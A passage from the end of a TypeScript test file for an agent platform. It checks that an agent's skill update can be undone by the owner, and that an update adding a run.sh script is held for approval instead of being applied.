    const ctx = await runFor(f, f.owner.id);
    const out = await call(deps, ctx, "update_skill_from_source", { name: "deploy" });
    expect(out.content).toBe("deploy: updated to v2.");
    const reply = await insertMessage(f.db, {
      orgId: f.org.id,
      channelId: f.general.id,
      author: { type: "agent", agentId: f.agent.id, runId: ctx.runId, hop: 1 },
      body: "Atualizei.",
    });
    await linkRunActions(f.db, f.org.id, ctx.runId ?? "", reply.id);
    const [receipt] = (await actionsFor(f.db, f.org.id, [reply.id])).get(reply.id) ?? [];
    expect(receipt).toMatchObject({ kind: "skill.updated", target: { type: "skill", id: skill.id } });
    await undoAgentAction({ db: f.db, pubsub: f.pubsub }, f.owner.id, f.org.id, receipt?.id ?? "");
    expect(await getSkill(f.db, f.owner.id, f.org.id, skill.id)).toMatchObject({ version: 3, body: "# v1" });

    gh.state.files = { "deploy/SKILL.md": skillMd("# v4"), "deploy/run.sh": "echo" };
    const scripted = await call(deps, await runFor(f, f.owner.id), "update_skill_from_source", {
      name: "deploy",
      why: "Novo script",
    });
    expect(scripted.content).toContain("deploy: the update adds or changes run.sh, so it waits for approval.");
    const [, card] = await cardsOf(f);
    expect(card?.meta).toMatchObject({
      bodyCode: "action_update_skills",
      actionCard: { kind: "update_skills", params: { skillIds: [skill.id], why: "Novo script" } },
    });
    expect((await getSkill(f.db, f.owner.id, f.org.id, skill.id)).version).toBe(3);
    const [row] = await f.db
      .select({ pending: schema.skills.pendingUpdate })
      .from(schema.skills)
      .where(and(eq(schema.skills.id, skill.id)));
    expect(row?.pending?.scripts).toEqual(["run.sh"]);
  });
});
